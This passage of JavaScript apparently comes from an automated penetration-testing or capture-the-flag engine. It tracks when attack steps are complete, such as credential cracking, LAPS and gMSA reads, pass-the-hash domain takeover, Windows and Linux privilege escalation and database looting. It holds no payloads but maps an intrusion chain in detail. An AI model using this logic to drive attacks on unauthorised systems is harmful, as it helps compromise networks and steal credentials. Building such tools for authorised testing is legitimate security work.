    var isRepeatablePerCredOrSession = this.id === 'crack-archive' || this.id === 'crack-ntlm' || this.id === 'crack-modular-hash' || this.id === 'gmsa-read' || this.id === 'mysql-loot' || this.id === 'cert-authenticate' || this.id === 'postgres-login' || this.id === 'mssql-login' || this.id === 'ssh-key-login' || this.id === 'linux-remote-exec' || this.id === 'own-domain-pth' || this.id === 'win-interactive-shell' || this.id === 'lateral-exec';
    if (allApplicableCompleted && !isRepeatablePerCredOrSession) return true;

    if (this.id === 'gpp-passwords' && facts.values) {
      var gppDone = valsOf('credential.plaintext').some(function (v) { return v && v.kind === 'gpp_plaintext'; })
        || valsOf('credential.available').some(function (v) { return v && (v.kind === 'gpp_plaintext' || v.method === 'gpp-decrypt' || v.via === 'gpp_password'); })
        || valsOf('credential.candidate').some(function (v) { return v && v.via === 'gpp_password' && v.password; });
      return !!gppDone;
    }
    if (this.id === 'laps-read' && facts.values) {
      var lapsDone = valsOf('ad.laps').some(function (v) { return v && (v.password || v.secret); })
        || valsOf('credential.available').concat(valsOf('credential.plaintext')).concat(valsOf('credential.candidate')).some(function (v) {
          return v && (/^laps/i.test(String(v.kind || '')) || v.via === 'laps' || v.method === 'laps');
        });
      return !!lapsDone;
    }
    if (this.id === 'gmsa-read' && facts.values) {
      var gmsaDone = valsOf('credential.available').concat(valsOf('credential.ntlm_hash')).concat(valsOf('credential.candidate')).some(function (v) {
        return v && (v.nthash || v.hash || v.password) && (v.user || v.username) && (v.method === 'gmsa' || v.via === 'gmsa' || /^gmsa/i.test(String(v.kind || '')));
      });
      return !!gmsaDone;
    }
    if (this.id === 'dpapi-secrets' && facts.values) {
      var dpapiDone = valsOf('credential.available').concat(valsOf('credential.plaintext')).concat(valsOf('credential.candidate')).some(function (v) {
        return v && (/^dpapi/i.test(String(v.kind || '')) || v.method === 'dpapi' || v.via === 'dpapi');
      });
      return !!dpapiDone;
    }
    var sMeta = v2GetActionMeta(this);
    // Cracking actions (crack-tgs, crack-asrep, crack-ntlm, etc.) require specific hash evidence.
    // Once a matching hash is cracked (or terminal escalation is held), the crack move is settled
    // even if alternative cracking tools (john vs hashcat --show) were not run.
    if (sMeta.isCrackMove && this.id !== 'crack-archive') {
      var reqHashes = sMeta.reqHashes;
      if (reqHashes.length > 0 && facts.has) {
        var fastH = canUseFastHave(facts, preHave) ? preHave : null;
        var hasHash = false;
        for (var rhi = 0; rhi < reqHashes.length; rhi++) {
          if (fastH ? fastH[reqHashes[rhi]] : facts.has(reqHashes[rhi])) { hasHash = true; break; }
        }
        if (hasHash) {
          var hasTgs = sMeta.reqHasTgs;
          var hasAsrep = sMeta.reqHasAsrep;
          var isModularHashMove = this.id === 'crack-modular-hash';
          var isNtlmCrackMove = this.id === 'crack-ntlm';
          var creds = valsOf('credential.available').concat(valsOf('credential.plaintext'));
          var cracked = creds.some(function (c) {
            if (!c) return false;
            var meth = (c.method || '').toLowerCase();
            var isCrack = meth.indexOf('crack') >= 0 || meth.indexOf('hashcat') >= 0 || meth.indexOf('john') >= 0;
            if (!isCrack) return false;
            var ht = String(c.hash_type || '').toLowerCase();
            if (hasTgs && ht && ht !== 'tgs' && ht !== 'krb5tgs') return false;
            if (hasAsrep && ht && ht !== 'asrep' && ht !== 'krb5asrep') return false;
            if (isNtlmCrackMove && ht && ht !== 'ntlm') return false;
            if (isModularHashMove && (!ht || ht === 'tgs' || ht === 'krb5tgs' || ht === 'asrep' || ht === 'krb5asrep' || ht === 'ntlm')) return false;
            return true;
          });
          var mootByEscalation = isModularHashMove
            ? (fastH ? !!fastH['loot.ntds'] : facts.has('loot.ntds'))
            : (this.id === 'crack-ntlm'
              ? false
              : (fastH
                ? !!(fastH['access.admin'] || fastH['access.system'] || fastH['access.root'] || fastH['loot.ntds'])
                : (facts.has('access.admin') || facts.has('access.system') || facts.has('access.root') || facts.has('loot.ntds'))));
          if (hasAsrep && !hasTgs) {
            return mootByEscalation || !hasUncrackedAsrep(facts);
          }
          if (isNtlmCrackMove) {
            var ntRemaining = collectUncrackedNtlmHashes(facts);
            if (ntRemaining.hasConcreteNtlmInput && (!ntRemaining.hashes.length || isCrackNtlmMootByRootedAdDomain(facts, ntRemaining))) {
              return true;
            }
            if (cracked && !mootByEscalation && ntRemaining.hasConcreteNtlmInput && ntRemaining.hashes.length > 0) return false;
          }
          if (isModularHashMove && cracked && !mootByEscalation && Array.isArray(allScoped)) { var lastCrackableIdx = -1, lastModCrackIdx = -1; for (var mhi = 0; mhi < allScoped.length; mhi++) { var mhf = allScoped[mhi]; if (!mhf || mhf.state !== 'supported') continue; if (mhf.kind === 'hash.crackable') lastCrackableIdx = mhi; else if (mhf.kind === 'credential.available' || mhf.kind === 'credential.plaintext') { var mhv = mhf.value || {}, mhm = String(mhv.method || '').toLowerCase(), mht = String(mhv.hash_type || '').toLowerCase(); if ((mhm.indexOf('crack') >= 0 || mhm.indexOf('hashcat') >= 0 || mhm.indexOf('john') >= 0) && mht && mht !== 'tgs' && mht !== 'krb5tgs' && mht !== 'asrep' && mht !== 'krb5asrep' && mht !== 'ntlm') lastModCrackIdx = mhi; } } if (lastCrackableIdx > lastModCrackIdx) return false; }
          if (cracked || mootByEscalation) return true;
          return false;
        }
      }
    }
    var have = canUseFastHave(facts, preHave) ? preHave : augmentProjectedKinds(facts, facts.kinds());
    if ((this.id === 'flag-hunt-windows' || this.id === 'flag-hunt-linux' || this.id === 'flag-hunt-root-windows' || this.id === 'flag-hunt-root-linux') && have['host.system_flag_sweep_complete']) return true;
    if ((this.id === 'flag-hunt-root-windows' || this.id === 'flag-hunt-root-linux') && have['host.root_flag_sweep_complete']) return true;
    if (this.id === 'flag-hunt-windows' && (have['access.admin'] || have['access.system'])) {
      var isDcHost = !!(have['ad.domain_controller'] || have['ad.dc_candidate'] || ((have['kerberos.reachable'] || have['port:88']) && (have['ldap.reachable'] || have['port:389'] || have['service.ldap'])));
      if (!isDcHost && facts && facts._resolvedContext && facts._resolvedContext.engagement && Array.isArray(facts._resolvedContext.engagement.targets)) {
        var dcTgt = (facts.context && facts.context.target) || facts._resolvedContext.target || '';
        isDcHost = facts._resolvedContext.engagement.targets.some(function (t) {
          return t && (t.ip === dcTgt || t.id === dcTgt) && String(t.role || '').toLowerCase() === 'dc';
        });
      }
      if (isDcHost) return true;
    }
    if (this.id === 'flag-hunt-windows' && have['host.user_flag_sweep_empty'] && !have['access.admin'] && !have['access.system']) return true;
    if (this.id === 'flag-hunt-windows' && have['objective.root_flag'] && (have['tunnel.reachable_via_pivot'] || have['ad.domain_controller'] || have['ad.dc_candidate'])) return true;
    if (this.id === 'sqlite-table-extract') {
      var hasSqlTables = !!(have['db.tables'] || have['db.tables_listed']);
      var hasSqlYield = !!(have['db.hashes'] || have['hash.crackable'] || have['hash.candidate'] || have['credential.plaintext'] || have['credential.available'] || have['db.creds']);
      if (hasSqlTables && hasSqlYield) {
        var sqEng = (facts._resolvedContext && facts._resolvedContext.engagement) || (root.OBOL && root.OBOL.store && root.OBOL.store.active ? root.OBOL.store.active() : null);
        var sqTgt = (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '';
        var dumpedUrls = Object.create(null);
        ((sqEng && sqEng.activities) || []).forEach(function (act) {
          if (!act) return;
          var aTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
          if (sqTgt && aTgt && aTgt !== sqTgt) return;
          var aCmd = String(act.command || act.dispatch || '');
          if ((act.action_id || act.actionId) !== 'sqlite-table-extract' && !/\bsqlite3?\b/i.test(aCmd)) return;
          if (act.outcome && act.outcome.kind === 'environment-error') return;
          var uMatches = aCmd.match(/https?:\/\/[^\s'"`;|&]+/gi) || [];
          uMatches.forEach(function (u) { dumpedUrls[u.toLowerCase().replace(/\/+$/, '')] = 1; });
        });
        var scopedList = allScoped || (Array.isArray(facts.facts) ? facts.facts : []);
        var lastTablesIdx = -1;
        for (var sti = 0; sti < scopedList.length; sti++) {
          var stf = scopedList[sti];
          if (stf && stf.state === 'supported' && (stf.kind === 'db.tables' || stf.kind === 'db.tables_listed')) lastTablesIdx = sti;
        }
        var hasNewUndumpedSqlite = false;
        for (var sai = 0; sai < scopedList.length; sai++) {
          var saf = scopedList[sai];
          if (!saf || saf.state !== 'supported' || !saf.value) continue;
          var isSqArt = (saf.kind === 'db.sqlite_file' || saf.kind === 'db.sqlite'
            || ((saf.kind === 'web.exposed_artifact' || saf.kind === 'web.file_leak') && saf.value.kind === 'sqlite'));
          if (!isSqArt) continue;
          var artPath = String(saf.value.path || '');
          var artUrl = String(saf.value.url || '').toLowerCase().replace(/\/+$/, '');
          if (/^\/(?:tmp|var\/tmp|dev\/shm)\//i.test(artPath)) continue;
          if (artUrl && dumpedUrls[artUrl]) continue;
          if (sai > lastTablesIdx) { hasNewUndumpedSqlite = true; break; }
        }
        if (!hasNewUndumpedSqlite) return true;
      }
      if (allApplicableCompleted || someCleanCompleted) return true;
    }
    if (this.id === 'windows-user-switch') {
      if (have['access.system'] || have['access.admin'] || have['objective.root_flag']) return true;
      var wswDone = valsOf('credential.validated').some(function (v) { return v && v.outcome === 'accepted' && (v.service === 'runas' || v.via === 'user-switch'); });
      return !!(wswDone || someCleanCompleted);
    }
    if (this.id === 'recon-irc') return !!(have['irc.channels'] || someCleanCompleted);
    if (this.id === 'remote-binary-artifact-triage') return !!someCleanCompleted;
    if (this.id === 'web-installer-setup-abuse') return !!(have['foothold.webshell'] || have['foothold.linux'] || have['foothold.windows'] || have['db.creds'] || someCleanCompleted);
    if (this.id === 'windows-old-hives') {
      return valsOf('loot.sam').some(function (v) { return v && !v.unparsed_hive; });
    }
    if (this.id === 'seimpersonate'
      || this.id === 'seloaddriver-abuse'
      || this.id === 'unquoted-service-path'
      || this.id === 'weak-service-permissions'
      || this.id === 'windows-service-dacl-abuse'
      || this.id === 'windows-dll-hijack'
      || this.id === 'windows-schtask-abuse'
      || this.id === 'uac-bypass'
      || this.id === 'com-hijack'
      || this.id === 'chm-payload-exec'
      || this.id === 'nsclient-web-privesc') {
      if (have['access.admin'] || have['access.system'] || have['objective.root_flag']) return true;
    }
    if (this.id === 'custom-script-triage' || this.id === 'windows-custom-script-triage') {
      if (have['privesc.script_inspected'] || have['access.admin'] || have['access.root'] || have['access.system'] || have['objective.root_flag'] || someCleanCompleted) return true;
    }
    if (this.id === 'dnsadmins-abuse') {
      if (have['access.admin'] || have['access.system'] || have['persistence.domain'] || hasLiveNtdsDump(facts, have)) return true;
    }
    if (this.id === 'wsus-abuse') {
      if (have['access.system'] || have['persistence.domain'] || have['loot.ntds'] || someCleanCompleted) return true;
    }
    if (this.id === 'sebackup-serestore-abuse') {
      if (have['access.admin'] || have['access.system'] || have['objective.root_flag']) return true;
      if (valsOf('loot.sam').some(function (v) { return v && !v.unparsed_hive; })) return true;
    }
    if (this.id === 'wildcard-symlink-privesc'
      || this.id === 'cron-abuse'
      || this.id === 'suid-gtfobins'
      || this.id === 'linux-ld-preload'
      || this.id === 'doas-abuse'
      || this.id === 'sudo-third-party-automation'
      || this.id === 'systemd-timer-abuse') {
      if (have['access.admin'] || have['access.root'] || have['objective.root_flag']) return true;
    }
    if (this.id === 'crack-archive') {
      if (have['access.admin'] || have['access.system'] || have['access.root']) return true;
      var archFactList = allScoped || (facts.facts || []);
      var lastArchIdx = -1, lastArchCrackIdx = -1, lastArchAt = 0, lastArchSrc = '';
      var allArchFiles = [];
      for (var afi = 0; afi < archFactList.length; afi++) {
        var af = archFactList[afi];
        if (!af || (af.state && af.state !== 'supported')) continue;
        if (af.kind === 'loot.material' && af.value && (af.value.kind === 'archive_file' || af.value.kind === 'archive' || af.value.kind === 'encrypted_archive' || af.value.via === 'archive-artifact')) {
          lastArchIdx = afi;
          lastArchAt = Number(af.created_at) || 0;
          lastArchSrc = String(af.source || '');
          var afFiles = Array.isArray(af.value.files) ? af.value.files : (af.value.file ? [af.value.file] : []);
          for (var afj = 0; afj < afFiles.length; afj++) {
            if (afFiles[afj] && allArchFiles.indexOf(afFiles[afj]) < 0) allArchFiles.push(afFiles[afj]);
          }
        } else if ((af.kind === 'credential.plaintext' || af.kind === 'credential.available' || af.kind === 'credential.candidate') && af.value) {
          if (af.kind === 'credential.candidate' && !af.value.password && !af.value.hash && !af.value.nthash) continue;
          var afm = String(af.value.method || af.value.kind || af.value.via || '').toLowerCase();
          var afAt = Number(af.created_at) || 0;
          var sameEnumPaste = af.source !== 'crack-archive' && ((lastArchAt > 0 && afAt > 0 && afAt === lastArchAt) || (lastArchSrc && af.source === lastArchSrc && afm.indexOf('john') < 0 && afm.indexOf('hashcat') < 0 && afm.indexOf('crack') < 0 && afm.indexOf('archive') < 0 && afm.indexOf('zip') < 0));
          if (!sameEnumPaste && (Boolean(af.value.discoveredPostFoothold) || afm.indexOf('john') >= 0 || afm.indexOf('hashcat') >= 0 || afm.indexOf('crack') >= 0 || afm.indexOf('archive') >= 0 || afm.indexOf('zip') >= 0 || afm.indexOf('config') >= 0)) {
            lastArchCrackIdx = afi;
          }
        }
      }
      if (lastArchIdx >= 0 && lastArchCrackIdx > lastArchIdx) return true;
      if (allArchFiles.length > 1) {
        var archEng = facts._resolvedContext && facts._resolvedContext.engagement;
        var archTgt = facts._resolvedContext && facts._resolvedContext.target;
        var archActs = (archEng && Array.isArray(archEng.activities)) ? archEng.activities : [];
        var untriedArch = allArchFiles.some(function (candPath) {
          var base = String(candPath).split(/[\\/]/).pop();
          if (!base) return false;
          return !archActs.some(function (act) {
            if (!act || (archTgt && act.target && act.target !== archTgt)) return false;
            var blob = String(act.command || '') + ' ' + String(act.dispatch || '');
            return (act.action_id === 'crack-archive' || /\b(?:zip2john|rar2john|7z2john|fcrackzip|john|hashcat|unzip|7za?)\b/i.test(blob)) && blob.indexOf(base) >= 0;
          });
        });
        if (untriedArch) return false;
      }
      if (someApplicableCompleted) return true;
      if (lastArchIdx >= 0) return lastArchCrackIdx > lastArchIdx;
    }
    if ((this.id === 'flag-hunt-windows' || this.id === 'flag-hunt-linux') && someApplicableCompleted && !have['objective.local_flag'] && !have['objective.flag_located_local'] && !have['access.admin'] && !have['access.system'] && !have['access.root']) {
      var someFlagCmdCompleted = appList.some(function (entry) {
        return entry.cmd && (entry.cmd.win || (entry.cmd.settled_by && entry.cmd.settled_by.indexOf('objective.local_flag') >= 0)) && facts.commandCompleted(action, entry.cmd, entry.index);
      });
      if (someFlagCmdCompleted) return true;
    }
    if (this.id === 'bloodhound-collect') {
      var bhEng = facts._resolvedContext && facts._resolvedContext.engagement;
      var bhLive = !!(bhEng && Array.isArray(bhEng.activities) && bhEng.activities.length > 0);
      var bhIngested = !!(have['ad.attack_paths'] || (bhEng && bhEng.bloodhound) || (Array.isArray(facts.facts) && facts.facts.some(function (f) {
        return f && f.state === 'supported' && f.kind === 'ad.graph.collected' && (f.source === 'bloodhound ingest' || (f.value && f.value.users !== undefined));
      })));
      if (bhIngested || (have['ad.graph.collected'] && !bhLive)) return true;
      if (bhLive && !bhIngested) {
        var bhDry = facts.hasCompletedNegativeDry && facts.hasCompletedNegativeDry('bloodhound-collect', facts.context && facts.context.target);
        return !!bhDry;
      }
    }
    if (facts.context && !sMeta.isObjectiveFlagOnly) {
      var eng = facts._resolvedContext && facts._resolvedContext.engagement;
      var tgtIp = facts.context.target || '';
      if (eng && Array.isArray(eng.activities)) {
        var latestAct = null, latestAt = -Infinity, newestFirst = !(eng.activities.length >= 2 && Number(eng.activities[0] && eng.activities[0].at) < Number(eng.activities[eng.activities.length - 1] && eng.activities[eng.activities.length - 1].at));
        for (var mai = newestFirst ? 0 : eng.activities.length - 1; newestFirst ? (mai < eng.activities.length) : (mai >= 0); newestFirst ? mai++ : mai--) {
          var mAct = eng.activities[mai];
          if (mAct && (mAct.action_id || mAct.actionId) === action.id && (!tgtIp || !mAct.target || mAct.target === tgtIp)) {
            if (typeof mAct.at === 'number') {
              if (newestFirst ? (mAct.at > latestAt) : (mAct.at >= latestAt)) { latestAt = mAct.at; latestAct = mAct; }
            } else {
              latestAct = mAct;
              break;
            }
          }
        }
        if (latestAct) {
          var isOtherHostOmittedPartial = !!(this.id === 'nmap-fast-open-ports'
            && latestAct.outcome && latestAct.outcome.kind === 'partial'
            && /Nmap --open hid/i.test(String(latestAct.outcome.title || ''))
            && (facts.has('ports.open') || facts.has('scan.nmap.quick'))
            && !(getDegradedNmapState(facts).degraded && !getDegradedNmapState(facts).quickRecovered));
          if (latestAct.outcome && latestAct.outcome.kind === 'partial' && !isOtherHostOmittedPartial) return false;
          if ((this.commands || []).length === 1 && !someApplicableCompleted) return false;
        }
      }
    }
    // True once every produced kind is already proven - re-running gains no new facts.
    var rawPk = this.produces || [];
    if (!rawPk.length) return false;
    var pk = sMeta.settledPk;
    if (!sMeta.hasPrimaryPk && facts.commandCompleted) {
      if (isGuidedSeq ? allRequiredSeqCleanCompleted : someCleanCompleted) return true;
    }
    if (this.id === 'pivot-ligolo' && ligoloAwaitingKernelRoute(facts)) {
      return false;
    }
    if (this.id === 'pivot-reach-listener') {
      if (have['pivot.active'] || have['tunnel.route'] || have['tunnel.socks'] || have['pivot.ports']) return true;
      return appList.some(function (entry) {
        return entry.cmd && /(?:nmap|curl|Invoke-WebRequest)\b/i.test(String(entry.cmd.run || '')) && cleanFn(action, entry.cmd, entry.index);
      });
    }
    if (this.id === 'recon-smtp' && (have['smtp.users'] || someCleanCompleted)) {
      return true;
    }
    if (this.id === 'mysql-login') {
      var myEng = (facts && facts._resolvedContext && facts._resolvedContext.engagement) || (OBOL.store && OBOL.store.active && OBOL.store.active());
      var myTgt = (facts && facts.context && facts.context.target) || (facts && facts._resolvedContext && facts._resolvedContext.target) || '';
      if (myEng && Array.isArray(myEng.activities)) {
        var myEmptySettled = myEng.activities.some(function (act) {
          if (!act) return false;
          var aTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
          if (myTgt && aTgt && aTgt !== myTgt) return false;
          var outTxt = String(act.output || act.stdout || '');
          return /\[OBOL-MYSQL\][^\r\n]*\bstatus=empty_default_schemas\b/i.test(outTxt) && !/\[OBOL-MYSQL\][^\r\n]*\bstatus=dumped\b/i.test(outTxt);
        });
        if (myEmptySettled) return true;
      }
    }
    if (this.id === 'ad-path-manual' && ((have['ad.attack_paths'] && have['ad.acl_lead']) || have['ad.control_paths'])) return true;
    if (this.id === 'bloodyad-acl' || this.id === 'ad-acl-abuse') {
      if (have['ad.domain_control'] || have['hash.krbtgt'] || have['loot.ntds']) return true;
      var allAclCleanCompleted = appList.length > 0 && appList.every(function (entry) { return cleanFn(action, entry.cmd, entry.index); });
      if (allAclCleanCompleted && !have['ad.acl_lead'] && !have['ad.control_paths']) return true;
      var aclEng = facts._resolvedContext && facts._resolvedContext.engagement;
      if (aclEng && Array.isArray(aclEng.activities) && aclEng.activities.length > 0) return false;
      return Boolean(have['ad.control_paths']);
    }
    if ((this.id === 'linux-enum' || this.id === 'windows-enum') && !have['objective.root_flag']) {
      var hasLiveEnumEng = !!(facts && facts.context && facts._resolvedContext && facts._resolvedContext.engagement);
      var hasFullPeasEnum = Boolean(have['host.local_enum']);
      if (hasLiveEnumEng && !someApplicableCompleted && !hasFullPeasEnum && !have['access.admin'] && !have['access.system'] && !have['access.root']) return false;
      var enumFhKind = this.id === 'linux-enum' ? 'foothold.linux' : 'foothold.windows';
      var enumFactList = allScoped || (facts.facts || []);
      var lastLeadsIdx = -1;
      var allFhUsers = Object.create(null), allFhCount = 0;
      for (var efi = 0; efi < enumFactList.length; efi++) {
        var ef = enumFactList[efi];
        if (!ef || (ef.state && ef.state !== 'supported')) continue;
        if (ef.kind === 'privesc.leads') lastLeadsIdx = efi;
        else if (ef.kind === enumFhKind && ef.value) {
          var rawFhU = String(ef.value.user || ef.value.identity || ef.value.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
          if (rawFhU && !/^(?:root|administrator|system|nt authority\\system)$/.test(rawFhU) && !allFhUsers[rawFhU]) {
            allFhUsers[rawFhU] = 1;
            allFhCount++;
          }
        }
      }
      if (allFhCount >= 1 && lastLeadsIdx >= 0) {
        var beforeLeadsUsers = Object.create(null);
        for (var bfi = 0; bfi <= lastLeadsIdx; bfi++) {
          var bf = enumFactList[bfi];
          if (!bf || (bf.state && bf.state !== 'supported') || bf.kind !== enumFhKind || !bf.value) continue;
          var bFhU = String(bf.value.user || bf.value.identity || bf.value.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
          if (bFhU) beforeLeadsUsers[bFhU] = 1;
        }
        for (var afi = lastLeadsIdx + 1; afi < enumFactList.length; afi++) {
          var af = enumFactList[afi];
          if (!af || (af.state && af.state !== 'supported') || af.kind !== enumFhKind || !af.value) continue;
          var aFhU = String(af.value.user || af.value.identity || af.value.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
          if (aFhU && !/^(?:root|administrator|system|nt authority\\system)$/.test(aFhU) && !beforeLeadsUsers[aFhU]) {
            return false;
          }
        }
      }
      if (this.id === 'linux-enum') {
        if (have['access.admin'] || have['access.system'] || have['access.root']) return true;
        var hasPeasCmdDone = appList.some(function (entry) {
          var m = entry && entry.cmd && String(entry.cmd.method || '');
          return (m === 'loadout' || m === 'inband' || m === 'ssh_stream') && facts.commandCompleted(action, entry.cmd, entry.index);
        });
        return Boolean(hasFullPeasEnum || (hasPeasCmdDone && have['privesc.leads']));
      }
      if ((someApplicableCompleted || hasFullPeasEnum) && (have['privesc.leads'] || have['host.local_enum'])) return true;
    }
    var latestWasDry = !!(latestAct && latestAct.outcome && latestAct.outcome.kind === 'completed-negative');
    if (facts.context && !have['objective.root_flag'] && this.id === 'linux-user-switch') {
      if (have['access.admin'] || have['access.root'] || have['objective.root_flag']) return true;
      var swSeqFacts = allScoped || (facts.facts || []);
      var lastSuValIdx = -1, lastNewSwitchPwIdx = -1;
      var swCandInfo = computeLinuxSwitchCandidates(facts);
      var ownedPwMap = swCandInfo.ownedPasswordMap || Object.create(null);
      var dryAt = (latestWasDry && latestAct && typeof latestAct.at === 'number') ? latestAct.at : -Infinity;
      var hasPwAfterDry = false;
      for (var sui = 0; sui < swSeqFacts.length; sui++) {
        var suf = swSeqFacts[sui];
        if (!suf || (suf.state && suf.state !== 'supported')) continue;
        var suv = suf.value || {};
        if ((suf.kind === 'credential.validated' && suv.service === 'su' && suv.outcome === 'accepted') || suf.source === 'linux-user-switch') {
          lastSuValIdx = sui;
        } else if (suf.kind === 'credential.available' || suf.kind === 'credential.plaintext' || suf.kind === 'credential.password' || suf.kind === 'credential.candidate' || suf.kind === 'web.cms') {
          var suPool = [];
          var suPw = String(suv.password || '').trim();
          if (suPw) suPool.push(suPw);
          if (Array.isArray(suv.values)) {
            for (var svi = 0; svi < suv.values.length; svi++) {
              var svItem = String(suv.values[svi] || '').trim();
              if (svItem) suPool.push(svItem);
            }
          }
          for (var spi = 0; spi < suPool.length; spi++) {
            var spVal = suPool[spi];
            if (spVal && !ownedPwMap[spVal] && String(suv.method || suv.via || '') !== 'su') {
              lastNewSwitchPwIdx = sui;
              var sfAt = typeof suf.created_at === 'number' ? suf.created_at : (typeof suf.at === 'number' ? suf.at : NaN);
              if (latestWasDry && !isNaN(sfAt) && sfAt > dryAt) hasPwAfterDry = true;
            }
          }
        }
      }
      if ((someCleanCompleted || lastSuValIdx >= 0) && (have['privesc.sudo_rights'] || lastNewSwitchPwIdx <= lastSuValIdx)) return true;
      if (latestWasDry && !hasPwAfterDry) return true;
      return false;
    }
    if (facts.context && !have['objective.root_flag'] && !latestWasDry) {
      var seqFacts = allScoped || (facts.facts || []);
      if (this.id === 'cert-authenticate') {
        var lastCertIdx = -1, lastCertAuthIdx = -1;
        for (var ci0 = 0; ci0 < seqFacts.length; ci0++) {
          var cfItem = seqFacts[ci0];
          if (!cfItem || (cfItem.state && cfItem.state !== 'supported')) continue;
          if (cfItem.kind === 'credential.certificate') lastCertIdx = ci0;
          var cfVal = cfItem.value || {};
          if (cfItem.source === 'cert-authenticate' || cfItem.kind === 'kerberos.tickets' || (cfItem.kind === 'hash.ntlm' && /certipy|pkinit|pfx/i.test(String(cfVal.via || cfVal.method || cfVal.tool || '')))) {
            lastCertAuthIdx = ci0;
          }
        }
        if (lastCertIdx >= 0 && lastCertIdx > lastCertAuthIdx) return false;
      } else if (this.id === 'postgres-login') {
        var lastPgSessIdx = -1, hasPgLootAfter = false;
        for (var pgi = 0; pgi < seqFacts.length; pgi++) {
          var pgf = seqFacts[pgi];
          if (!pgf || (pgf.state && pgf.state !== 'supported')) continue;
          if (pgf.kind === 'db.session' && lastPgSessIdx < 0) lastPgSessIdx = pgi;
          if (lastPgSessIdx >= 0 && pgi > lastPgSessIdx && (pgf.kind === 'db.creds' || pgf.kind === 'hash.crackable' || pgf.kind === 'loot.material')) {
            hasPgLootAfter = true;
          }
        }
        if (!hasPgLootAfter) return false;
      } else if (this.id === 'mssql-login') {
        if (have['mssql.sysadmin'] || have['db.admin']) return true;
        var lastMssqlIdx = -1, lastMsCredIdx = -1;
        for (var msi = 0; msi < seqFacts.length; msi++) {
          var msf = seqFacts[msi];
          if (!msf || (msf.state && msf.state !== 'supported')) continue;
          if (msf.kind === 'db.session' || msf.kind === 'mssql.authenticated') lastMssqlIdx = msi;
          else if (msf.kind === 'credential.available' || msf.kind === 'credential.plaintext' || msf.kind === 'hash.ntlm') lastMsCredIdx = msi;
        }
        if (lastMsCredIdx > lastMssqlIdx) return false;
        // Keep mssql-login open after initial auth until -M mssql_priv (commands[1]) tests sysadmin/IMPERSONATE paths.
        if (facts.commandCompleted && this.commands && this.commands[1] && /-M\s+mssql_priv\b/i.test(this.commands[1].run || '')) {
          var hasMssqlAuthNoAdmin = Boolean(have['mssql.authenticated'] || have['db.session'] || (this.commands[0] && facts.commandCompleted(this, this.commands[0], 0)));
          if (hasMssqlAuthNoAdmin && !facts.commandCompleted(this, this.commands[1], 1)) return false;
        }
      } else if (this.id === 'container-escape' && !allApplicableCompleted) {
        return false;
      } else if (this.id === 'ssh-key-login' || this.id === 'linux-remote-exec') {
        var lastSshFootIdx = -1, lastSshKeyIdx = -1, lastLinuxCredIdx = -1;
        for (var ssi = 0; ssi < seqFacts.length; ssi++) {
          var ssf = seqFacts[ssi];
          if (!ssf || (ssf.state && ssf.state !== 'supported')) continue;
          var ssv = ssf.value || {};
          if ((ssf.kind === 'ssh.authenticated' && (this.id === 'ssh-key-login' || facts.has('foothold.linux') || facts.has('access.shell'))) || ((ssf.kind === 'foothold.linux' || ssf.kind === 'access.shell') && /^(?:ssh|sshpass)$/i.test(String(ssv.tool || ssv.via || ssv.service || '')))) {
            lastSshFootIdx = ssi;
          } else if (ssf.kind === 'loot.ssh_key' || ssf.kind === 'credential.ssh_key') {
            lastSshKeyIdx = ssi;
            lastLinuxCredIdx = ssi;
          } else if (ssf.kind === 'credential.available' || ssf.kind === 'credential.plaintext' || ssf.kind === 'credential.password') {
            var ssvMethod = String(ssv.method || ssv.via || '');
            var isLocalPostFootSecret = lastSshFootIdx >= 0 && String(ssv.user || ssv.username || '').toLowerCase() !== 'root'
              && (Boolean(ssv.discoveredPostFoothold) || /^(?:config-|cms-|[a-z0-9_-]+-config$|mysqli-|jdbc-|su$|john$|hashcat$)/i.test(ssvMethod) || ssf.source === 'crack-archive' || ssf.source === 'linux-user-switch');
            if (!isLocalPostFootSecret) lastLinuxCredIdx = ssi;
          }
        }
        if (this.id === 'ssh-key-login' && ((!someCleanCompleted && lastSshFootIdx < 0) || lastSshKeyIdx > lastSshFootIdx)) return false;
        if (this.id === 'linux-remote-exec' && ((!someCleanCompleted && lastSshFootIdx < 0) || lastLinuxCredIdx > lastSshFootIdx)) return false;
      } else if (this.id === 'linux-user-switch') {
        if (have['access.admin'] || have['access.root'] || have['objective.root_flag']) return true;
        var lastSuValIdx = -1, lastNewSwitchPwIdx = -1;
        var swCandInfo = computeLinuxSwitchCandidates(facts);
        var ownedPwMap = swCandInfo.ownedPasswordMap || Object.create(null);
        for (var sui = 0; sui < seqFacts.length; sui++) {
          var suf = seqFacts[sui];
          if (!suf || (suf.state && suf.state !== 'supported')) continue;
          var suv = suf.value || {};
          if ((suf.kind === 'credential.validated' && suv.service === 'su' && suv.outcome === 'accepted') || suf.source === 'linux-user-switch') {
            lastSuValIdx = sui;
          } else if (suf.kind === 'credential.available' || suf.kind === 'credential.plaintext' || suf.kind === 'credential.password' || suf.kind === 'credential.candidate') {
            var suPw = String(suv.password || '').trim();
            if (suPw && !ownedPwMap[suPw] && String(suv.method || suv.via || '') !== 'su') {
              lastNewSwitchPwIdx = sui;
            }
          }
        }
        if ((someCleanCompleted || lastSuValIdx >= 0) && (have['privesc.sudo_rights'] || lastNewSwitchPwIdx <= lastSuValIdx)) return true;
        return false;
      } else if (this.id === 'git-exposed') {
        if (have['web.git_dumped'] || (have['web.source'] && (have['credential.candidate'] || have['credential.available'])) || (someCleanCompleted && (have['credential.available'] || have['credential.candidate'] || have['web.source']))) return true;
      } else if (this.id === 'own-domain-pth') {
        var lastNtdsIdx = -1, lastDaShellIdx = -1;
        for (var odi = 0; odi < seqFacts.length; odi++) {
          var odf = seqFacts[odi];
          if (!odf || (odf.state && odf.state !== 'supported')) continue;
          if (odf.kind === 'loot.ntds') lastNtdsIdx = odi;
          else if (odf.kind === 'access.system' || ((odf.kind === 'foothold.windows' || odf.kind === 'access.desktop') && /^administrator$/i.test(String((odf.value && (odf.value.user || odf.value.username || odf.value.identity)) || '').replace(/^.*[\\/]/, '').split('@')[0].trim()))) {
            lastDaShellIdx = odi;
          }
        }
        if (lastDaShellIdx < 0 || (lastNtdsIdx >= 0 && lastDaShellIdx <= lastNtdsIdx)) return false;
